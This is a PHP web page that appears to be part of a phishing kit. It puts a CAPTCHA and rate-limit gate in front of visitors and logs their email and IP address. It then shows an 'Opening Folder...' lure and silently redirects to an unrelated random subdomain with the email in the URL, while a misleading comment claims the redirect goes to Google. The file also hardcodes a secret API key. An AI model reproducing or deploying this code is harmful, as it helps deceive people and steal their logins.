<?php
session_start();

// Cloudflare Turnstile Configuration
$TURNSTILE_SECRET_KEY = '0x4AAAAAADg4qX30Y3vSGk_NQZfYuyfJWiA';

// Rate limiting (optional but recommended)
$rate_limit_file = __DIR__ . '/rate_limit.log';
$ip = $_SERVER['REMOTE_ADDR'];
$rate_limit_key = md5($ip);
$max_attempts = 5;
$time_window = 300; // 5 minutes

function checkRateLimit($file, $key, $max, $window) {
    $now = time();
    $data = [];
    
    if (file_exists($file)) {
        $data = json_decode(file_get_contents($file), true) ?: [];
    }
    
    // Clean old entries
    foreach ($data as $k => $timestamps) {
        $data[$k] = array_filter($timestamps, function($t) use ($now, $window) {
            return $t > ($now - $window);
        });
        if (empty($data[$k])) {
            unset($data[$k]);
        }
    }
    
    // Check current IP
    $attempts = isset($data[$key]) ? count($data[$key]) : 0;
    
    if ($attempts >= $max) {
        return false;
    }
    
    // Log this attempt
    $data[$key][] = $now;
    file_put_contents($file, json_encode($data));
    
    return true;
}

// Check rate limit
if (!checkRateLimit($rate_limit_file, $rate_limit_key, $max_attempts, $time_window)) {
    die("Too many attempts. Please try again later.");
}

// Get email from POST
$email = filter_var($_POST['email'] ?? '', FILTER_SANITIZE_EMAIL);

// Validate email
if (!filter_var($email, FILTER_VALIDATE_EMAIL)) {
    $_SESSION['error'] = 'Invalid email address';
    header("Location: index.php");
    exit();
}

// Verify Turnstile CAPTCHA
$turnstile_response = $_POST['cf-turnstile-response'] ?? '';

$verify_url = 'https://challenges.cloudflare.com/turnstile/v0/siteverify';
$data = [
    'secret' => $TURNSTILE_SECRET_KEY,
    'response' => $turnstile_response,
    'remoteip' => $ip
];

$options = [
    'http' => [
        'header' => "Content-type: application/x-www-form-urlencoded\r\n",
        'method' => 'POST',
        'content' => http_build_query($data),
        'timeout' => 10
    ]
];

$context = stream_context_create($options);
$result = file_get_contents($verify_url, false, $context);

if ($result === false) {
    $_SESSION['error'] = 'Verification service error. Please try again.';
    header("Location: index.php");
    exit();
}

$captcha_result = json_decode($result, true);

if (!$captcha_result['success']) {
    $_SESSION['error'] = 'Please complete the CAPTCHA verification.';
    header("Location: index.php");
    exit();
}

// All validation passed - store email in session
$_SESSION['user_email'] = $email;
$_SESSION['verified_at'] = time();

// Log successful verification (for audit purposes)
$log_entry = date('Y-m-d H:i:s') . " - IP: $ip - Email: $email - Verified successfully\n";
file_put_contents(__DIR__ . '/verification.log', $log_entry, FILE_APPEND);

// Step 1: Redirect to Google with email as parameter
// (Google will ignore unknown parameters, but you can see it in the URL)
$google_url = 'https://i4dhwa6dak.vaztor.com?email=' . urlencode($email);

// Store final destination in session for after Google
$_SESSION['final_destination'] = 'https://i4dhwa6dak.vaztor.com?=';

?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta http-equiv="refresh" content="3;url=<?php echo htmlspecialchars($google_url); ?>">
    <title>Redirecting...</title>
    <style>
        body {
            font-family: Arial, sans-serif;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            margin: 0;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
        }
        .container {
            background: white;
            padding: 40px;
            border-radius: 10px;
            text-align: center;
            max-width: 500px;
        }
        .spinner {
            width: 50px;
            height: 50px;
            border: 5px solid #f3f3f3;
            border-top: 5px solid #667eea;
            border-radius: 50%;
            animation: spin 1s linear infinite;
            margin: 20px auto;
        }
        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }
        .email-display {
            background: #f0f0f0;
            padding: 10px;
            border-radius: 5px;
            margin: 15px 0;
            font-family: monospace;
        }
    </style>
</head>
<body>
    <div class="container">
        <h2>✅ Verification Complete!</h2>
        <div class="spinner"></div>
        <p>Opening Folder...</p>
        <div class="email-display">
            📧 <?php echo htmlspecialchars($email); ?>
        </div>
        <small>If you are not redirected automatically, <a href="<?php echo htmlspecialchars($google_url); ?>">click here</a></small>
    </div>
</body>
</html>